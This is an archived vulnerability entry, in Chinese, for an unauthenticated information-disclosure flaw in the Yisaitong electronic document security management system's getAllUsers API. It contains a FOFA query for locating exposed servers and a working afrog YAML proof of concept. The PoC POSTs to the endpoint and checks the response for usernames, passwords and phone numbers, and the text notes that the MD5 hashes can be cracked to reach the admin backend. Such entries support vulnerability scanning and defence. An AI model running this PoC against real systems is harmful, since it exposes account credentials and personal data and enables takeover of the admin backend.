---
title: 'yisaitong-getallusers-disclosure: 亿赛通电子文档安全管理系统 getAllUsers 信息泄露漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 亿赛通电子文档安全管理系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yisaitong-getallusers-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/irD0oFkfxuVhiEDw5bOF2rCVUmOFWSlgDendgk--u07eEDfL1VExPoPmjWFmHG2VjTcZFuUv71F8_DYehrRNCnmd34ceF-Da7xb8T0keGK2Q5GGnjCsxWiXyAiwP96tnYndVsI6QEJzXzDYrE3ykXI7EVEtbLJngZIfwRqzd5CXeT9Y
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%BA%BF%E8%B5%9B%E9%80%9A%E7%94%B5%E5%AD%90%E6%96%87%E6%A1%A3%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E4%BA%BF%E8%B5%9B%E9%80%9A%E7%94%B5%E5%AD%90%E6%96%87%E6%A1%A3%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FgetAllUsers%E8%BA%AB%E4%BB%BD%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.md
- https://ddpoc.com/DVB-2024-7982.html
- https://cn-sec.com/archives/3081941.html
- http://download.csdn.net/blog/column/10118303/141284624
---

# yisaitong-getallusers-disclosure: 亿赛通电子文档安全管理系统 getAllUsers 信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/irD0oFkfxuVhiEDw5bOF2rCVUmOFWSlgDendgk--u07eEDfL1VExPoPmjWFmHG2VjTcZFuUv71F8_DYehrRNCnmd34ceF-Da7xb8T0keGK2Q5GGnjCsxWiXyAiwP96tnYndVsI6QEJzXzDYrE3ykXI7EVEtbLJngZIfwRqzd5CXeT9Y) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：亿赛通电子文档安全管理系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: body="/CDGServer3/index.jsp"亿赛通电子文档安全管理系统 /CDGServer3/openapi/getAllUsers 接口处存在信息泄露漏洞，未经身份验证的远程攻击者可利用此漏洞获取后台账号密码等敏感信息，进一步MD5解密即可登录后台，使系统处于极不安全的状态。

## PoC

```yaml
id: yisaitong-getallusers-disclosure

info:
  name: 亿赛通电子文档安全管理系统 getAllUsers 信息泄露漏洞
  author: Superhero
  severity: high
  description: |-
    fofa: body="/CDGServer3/index.jsp"
    亿赛通电子文档安全管理系统 /CDGServer3/openapi/getAllUsers 接口处存在信息泄露漏洞，未经身份验证的远程攻击者可利用此漏洞获取后台账号密码等敏感信息，进一步MD5解密即可登录后台，使系统处于极不安全的状态。
  reference:
    - https://mp.weixin.qq.com/s?__biz=MzkzMTcwMTg1Mg==&mid=2247486682&idx=1&sn=668809e5f2f46672da6cf65f924a2697&chksm=c267b9e9f51030ff79539087a735c4a95094cc4a94528a5e6521769d9e74903c9fc1a3d94d55&token=522460222&lang=zh_CN#rd
  tags: Information disclosure

rules:
  r0:
    request:
      method: POST
      path: /CDGServer3/openapi/getAllUsers
      body: pageSize=100&pageNumber=1
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'password') && 
      response.body.bcontains(b'username') &&
      response.body.bcontains(b'"code":0') &&
      response.body.bcontains(b'surname') &&
      response.body.bcontains(b'mobilephone')
expression: r0()
```

独立文件：[`pocs/2025/2025_yisaitong-getallusers-disclosure-亿赛通电子文档安全管理系统-getallusers-信息泄露漏洞.yaml`](../../pocs/2025/2025_yisaitong-getallusers-disclosure-亿赛通电子文档安全管理系统-getallusers-信息泄露漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yisaitong-getallusers-disclosure.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%BA%BF%E8%B5%9B%E9%80%9A%E7%94%B5%E5%AD%90%E6%96%87%E6%A1%A3%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E4%BA%BF%E8%B5%9B%E9%80%9A%E7%94%B5%E5%AD%90%E6%96%87%E6%A1%A3%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FgetAllUsers%E8%BA%AB%E4%BB%BD%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.md
- https://ddpoc.com/DVB-2024-7982.html
- https://cn-sec.com/archives/3081941.html
- http://download.csdn.net/blog/column/10118303/141284624
